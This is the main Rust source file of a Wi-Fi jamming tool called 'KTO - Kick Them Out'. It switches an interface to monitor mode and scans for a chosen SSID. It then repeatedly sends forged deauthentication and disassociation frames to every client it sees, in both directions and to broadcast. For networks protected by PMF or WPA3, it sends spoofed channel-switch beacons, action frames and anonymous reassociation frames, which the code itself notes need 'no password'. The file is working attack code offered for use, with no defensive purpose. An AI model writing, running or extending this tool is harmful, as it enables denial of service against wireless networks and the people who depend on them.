mod art;
mod cli;
mod dot11;
mod frames;
mod net;
mod util;

use std::collections::HashMap;
use std::os::unix::io::RawFd;
use std::process::{exit, Command};
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

use cli::Config;
use util::{bad, bold, fmt_mac, good, info, kick, warn, Mac, BROADCAST};

static STOP: AtomicBool = AtomicBool::new(false);

extern "C" fn on_sigint(_: libc::c_int) {
    STOP.store(true, Ordering::SeqCst);
}

struct Target {
    bssid: Mac,
    ssid: String,
    channel: u8,
    pmf: bool,
    wpa3: bool,
    rsn_ie: Vec<u8>,
}

fn main() {
    let cfg = cli::parse();

    if unsafe { libc::geteuid() } != 0 {
        bad("Must be run as root. Use sudo.");
        exit(1);
    }

    print_banner();

    let mut monitor_set = false;
    if cfg.auto_monitor {
        if set_monitor(&cfg.interface) {
            good(&format!("{} set to monitor mode", cfg.interface));
            monitor_set = true;
        } else {
            bad("Failed to enable monitor mode. Set it manually or check the interface name.");
            exit(1);
        }
    }

    let idx = match net::ifindex(&cfg.interface) {
        Some(i) => i,
        None => {
            bad(&format!("Interface not found: {}", cfg.interface));
            if monitor_set {
                restore_managed(&cfg.interface);
            }
            exit(1);
        }
    };

    let fd = match net::open_socket(idx) {
        Ok(fd) => fd,
        Err(e) => {
            bad(&format!("Socket setup failed: {e}"));
            if monitor_set {
                restore_managed(&cfg.interface);
            }
            exit(1);
        }
    };

    let mut whitelist = cfg.whitelist.clone();
    if let Some(mac) = net::iface_mac(&cfg.interface) {
        whitelist.insert(mac);
    }

    info(&format!("Interface  : {}", cfg.interface));
    info(&format!("Target SSID: {}", bold(&cfg.ssid)));

    let mut target = match discover(fd, &cfg) {
        Some(t) => t,
        None => {
            match cfg.bssid {
                Some(b) => bad(&format!(
                    "BSSID {} for SSID '{}' not found.",
                    fmt_mac(&b),
                    cfg.ssid
                )),
                None => bad(&format!("SSID '{}' not found.", cfg.ssid)),
            }
            cleanup(fd, &cfg, monitor_set);
            exit(1);
        }
    };

    // Lock onto the target's channel for the rest of the run.
    set_channel(&cfg.interface, target.channel);
    announce_target(&target, &cfg);

    unsafe {
        libc::signal(libc::SIGINT, on_sigint as *const () as libc::sighandler_t);
    }

    run(fd, &cfg, &mut target, &whitelist);

    cleanup(fd, &cfg, monitor_set);
}

fn run(fd: RawFd, cfg: &Config, target: &mut Target, whitelist: &std::collections::HashSet<Mac>) {
    let ap = target.bssid;
    let mut clients: HashMap<Mac, u64> = HashMap::new();
    // Forced targets: attacked every round whether or not we ever see them
    // transmit (covers an idle client that never shows up in a data frame).
    for c in &cfg.clients {
        clients.insert(*c, 0);
        info(&format!("Forced target: {}", bold(&fmt_mac(c))));
    }
    let mut seq: u16 = 0;
    let mut round: u64 = 0;
    let sleep_dur = Duration::from_secs_f64(cfg.sleep.max(0.01));
    // Round frequency varies with --sleep; log roughly once a second either way.
    let log_every = (1.0 / sleep_dur.as_secs_f64()).round().max(1.0) as u64;
    let mut last = Instant::now()
        .checked_sub(sleep_dur)
        .unwrap_or_else(Instant::now);
    let mut buf = [0u8; 4096];

    if cfg.scan_only {
        info("Scan-only mode: discovering clients, sending nothing.");
    } else {
        info("Running. Ctrl+C to stop.");
    }

    while !STOP.load(Ordering::SeqCst) {
        // Drain whatever is waiting without blocking.
        for _ in 0..512 {
            match net::recv(fd, &mut buf) {
                Some(n) => {
                    let frame = &buf[..n];
                    if let Some(bi) = dot11::parse_beacon(frame) {
                        if bi.bssid == ap {
                            target.pmf = bi.pmf;
                            target.wpa3 = bi.wpa3;
                            if !bi.rsn_ie.is_empty() {
                                target.rsn_ie = bi.rsn_ie;
                            }
                        }
                    } else if let Some(c) = dot11::data_client(frame, &ap) {
                        if c != ap && !whitelist.contains(&c) {
                            if let std::collections::hash_map::Entry::Vacant(e) = clients.entry(c) {
                                e.insert(0);
                                info(&format!("New client  : {}", bold(&fmt_mac(&c))));
                            }
                        }
                    }
                }
                None => break,
            }
        }

        if !cfg.scan_only && last.elapsed() >= sleep_dur {
            round += 1;
            attack_round(fd, cfg, target, &mut clients, &mut seq, round, log_every);
            last = Instant::now();
        } else {
            std::thread::sleep(Duration::from_millis(3));
        }
    }

    println!();
    summary(&clients);
}

fn attack_round(
    fd: RawFd,
    cfg: &Config,
    target: &Target,
    clients: &mut HashMap<Mac, u64>,
    seq: &mut u16,
    round: u64,
    log_every: u64,
) {
    let ap = target.bssid;
    let protected = target.pmf || target.wpa3;
    let pmf_vectors = protected || cfg.all_vectors;
    let classic_vectors = !protected || cfg.all_vectors;

    if pmf_vectors {
        if !cfg.disable_csa {
            for count in (0..6u8).rev() {
                *seq = seq.wrapping_add(1);
                let f = frames::csa_beacon(
                    &ap,
                    &target.ssid,
                    target.channel,
                    &target.rsn_ie,
                    cfg.csa_channel,
                    count,
                    *seq,
                    1,
                );
                net::send(fd, &f);
            }
            net::send(fd, &frames::csa_action(&ap, cfg.csa_channel, 3, 1));
        }
        if !cfg.disable_anon {
            for _ in 0..cfg.count.min(4) {
                *seq = seq.wrapping_add(1);
                net::send(fd, &frames::anon_reassociation(&ap, &target.ssid, *seq));
            }
        }
        if round.is_multiple_of(log_every) {
            kick(&format!(
                "PMF-resistant sweep: CSA -> ch {}, anonymous reassoc on {}",
                cfg.csa_channel,
                bold(&fmt_mac(&ap))
            ));
        }
    }

    if classic_vectors && !cfg.disable_deauth {
        let macs: Vec<Mac> = clients.keys().copied().collect();
        for c in &macs {
            for _ in 0..cfg.count {
                *seq = seq.wrapping_add(1);
                net::send(fd, &frames::deauth_from_ap(&ap, c, *seq, cfg.reason));
                net::send(
                    fd,
                    &frames::deauth_from_client(&ap, c, *seq, frames::REASON_LEAVING),
                );
                net::send(
                    fd,
                    &frames::disassoc_from_ap(&ap, c, *seq, frames::REASON_INACTIVITY),
                );
                net::send(
                    fd,
                    &frames::disassoc_from_client(&ap, c, *seq, frames::REASON_LEAVING_BSS),
                );
            }
            let n = clients.get_mut(c).unwrap();
            *n += 1;
            if round.is_multiple_of(log_every) {
                kick(&format!("Kicked {}  (bursts: {})", bold(&fmt_mac(c)), n));
            }
        }
        if cfg.broadcast || macs.is_empty() {
            for _ in 0..cfg.count {
                *seq = seq.wrapping_add(1);
                net::send(
                    fd,
                    &frames::deauth_from_ap(&ap, &BROADCAST, *seq, cfg.reason),
                );
            }
        }
    }
}

fn discover(fd: RawFd, cfg: &Config) -> Option<Target> {
    let channels: Vec<u8> = match cfg.channel {
        Some(c) => vec![c],
        None => default_channels(),
    };
    let dwell = if channels.len() == 1 {
        Duration::from_millis(1500)
    } else {
        Duration::from_millis(300)
    };
    info(&format!(
        "Scanning for '{}' across {} channel(s)...",
        cfg.ssid,
        channels.len()
    ));

    // Collect every BSSID that advertises the SSID, keyed by BSSID, so a
    // band-steered or mesh network doesn't get reduced to whichever radio we
    // happened to hear first. Two passes to catch slow or 5 GHz beacons.
    let mut found: HashMap<Mac, Target> = HashMap::new();
    let mut buf = [0u8; 4096];

    for _sweep in 0..2 {
        for &ch in &channels {
            if STOP.load(Ordering::SeqCst) {
                return None;
            }
            set_channel(&cfg.interface, ch);
            let t0 = Instant::now();
            while t0.elapsed() < dwell {
                match net::recv(fd, &mut buf) {
                    Some(n) => {
                        if let Some(bi) = dot11::parse_beacon(&buf[..n]) {
                            if bi.ssid.is_empty() || bi.ssid != cfg.ssid {
                                continue;
                            }
                            let channel = if bi.channel > 0 { bi.channel } else { ch };
                            let t = Target {
                                bssid: bi.bssid,
                                ssid: bi.ssid,
                                channel,
                                pmf: bi.pmf,
                                wpa3: bi.wpa3,
                                rsn_ie: bi.rsn_ie,
                            };
                            // An explicit BSSID is all we need; grab it and go.
                            if cfg.bssid == Some(t.bssid) {
                                return Some(t);
                            }
                            found.insert(t.bssid, t);
                        }
                    }
                    None => std::thread::sleep(Duration::from_millis(2)),
                }
            }
        }
    }

    select_target(found, cfg)
}

/// Pick one AP out of everything discovered for the SSID.
fn select_target(found: HashMap<Mac, Target>, cfg: &Config) -> Option<Target> {
    // If a specific BSSID was requested we only reach here when it was unseen.
    if cfg.bssid.is_some() {
        return None;
    }

    let mut aps: Vec<Target> = found.into_values().collect();
    if aps.is_empty() {
        return None;
    }
    if aps.len() == 1 {
        return aps.pop();
    }

    aps.sort_by_key(|t| t.channel);
    warn(&format!(
        "{} APs advertise '{}' (band-steering or mesh):",
        aps.len(),
        cfg.ssid
    ));
    for (i, t) in aps.iter().enumerate() {
        println!(
            "    [{}] {}  ch {:<3} {:<7} [{}]",
            i + 1,
            fmt_mac(&t.bssid),
            t.channel,
            band(t.channel),
            sec_label(t.pmf, t.wpa3)
        );
    }

    let idx = if unsafe { libc::isatty(0) } == 1 {
        prompt_index(aps.len())
    } else {
        warn("Non-interactive: using [1]. Pass --bssid to target a specific AP.");
        0
    };
    Some(aps.swap_remove(idx))
}

fn prompt_index(n: usize) -> usize {
    use std::io::Write;
    loop {
        print!("  Select AP [1-{n}] (Enter = 1): ");
        let _ = std::io::stdout().flush();
        let mut line = String::new();
        if std::io::stdin().read_line(&mut line).is_err() {
            return 0;
        }
        let s = line.trim();
        if s.is_empty() {
            return 0;
        }
        match s.parse::<usize>() {
            Ok(v) if (1..=n).contains(&v) => return v - 1,
            _ => warn("Invalid selection."),
        }
    }
}

fn band(ch: u8) -> &'static str {
    if ch <= 14 {
        "2.4GHz"
    } else {
        "5GHz"
    }
}

fn sec_label(pmf: bool, wpa3: bool) -> &'static str {
    if wpa3 {
        "WPA3/SAE"
    } else if pmf {
        "WPA2+PMF"
    } else {
        "WPA/WPA2"
    }
}

fn announce_target(t: &Target, cfg: &Config) {
    good(&format!(
        "Target {}  BSSID {}  ch {} {}  [{}]",
        bold(&t.ssid),
        fmt_mac(&t.bssid),
        t.channel,
        band(t.channel),
        sec_label(t.pmf, t.wpa3)
    ));

    if cfg.scan_only {
        return;
    }
    if t.pmf || t.wpa3 || cfg.all_vectors {
        info(&format!(
            "PMF/WPA3 path: CSA beacons -> ch {}, CSA action, anonymous reassociation (no password needed)",
            cfg.csa_channel
        ));
        if t.wpa3 {
            warn("WPA3+PMF is designed to resist forged frames; these vectors are best-effort, not guaranteed.");
        }
    } else {
        info("Open-management path: deauthentication + disassociation (both directions)");
    }
}

fn summary(clients: &HashMap<Mac, u64>) {
    if clients.is_empty() {
        info("No clients were kicked this session.");
        return;
    }
    info("Session summary:");
    let mut rows: Vec<(&Mac, &u64)> = clients.iter().collect();
    rows.sort_by(|a, b| b.1.cmp(a.1));
    for (mac, bursts) in rows {
        println!("    {:<20} {} bursts", fmt_mac(mac), bursts);
    }
}

fn print_banner() {
    let v = env!("CARGO_PKG_VERSION");
    println!("{}", util::red(art::ART));
    println!("\n{}\n", bold(&format!("KTO v{v} - Kick Them Out")));
}

fn cleanup(fd: RawFd, cfg: &Config, monitor_set: bool) {
    unsafe { libc::close(fd) };
    if monitor_set {
        info("Restoring interface to managed mode...");
        restore_managed(&cfg.interface);
    }
    info("Stopped.");
}

// --- OS plumbing (delegated to iproute2 / iw) ------------------------------

fn sh(cmd: &str, args: &[&str]) -> bool {
    Command::new(cmd)
        .args(args)
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status()
        .map(|s| s.success())
        .unwrap_or(false)
}

fn set_channel(iface: &str, channel: u8) {
    if channel == 0 {
        return;
    }
    sh(
        "iw",
        &["dev", iface, "set", "channel", &channel.to_string()],
    );
}

fn set_monitor(iface: &str) -> bool {
    sh("ip", &["link", "set", iface, "down"]);
    let ok = sh("iw", &["dev", iface, "set", "type", "monitor"]);
    sh("ip", &["link", "set", iface, "up"]);
    ok
}

fn restore_managed(iface: &str) {
    sh("ip", &["link", "set", iface, "down"]);
    sh("iw", &["dev", iface, "set", "type", "managed"]);
    sh("ip", &["link", "set", iface, "up"]);
}

fn default_channels() -> Vec<u8> {
    // 2.4 GHz plus the non-DFS 5 GHz channels. DFS channels are skipped: they
    // slow the sweep a lot and home APs rarely use them. Use -c to lock a
    // known channel (including DFS) instantly.
    let mut ch: Vec<u8> = (1..=13).collect();
    ch.extend_from_slice(&[36, 40, 44, 48, 149, 153, 157, 161, 165]);
    ch
}
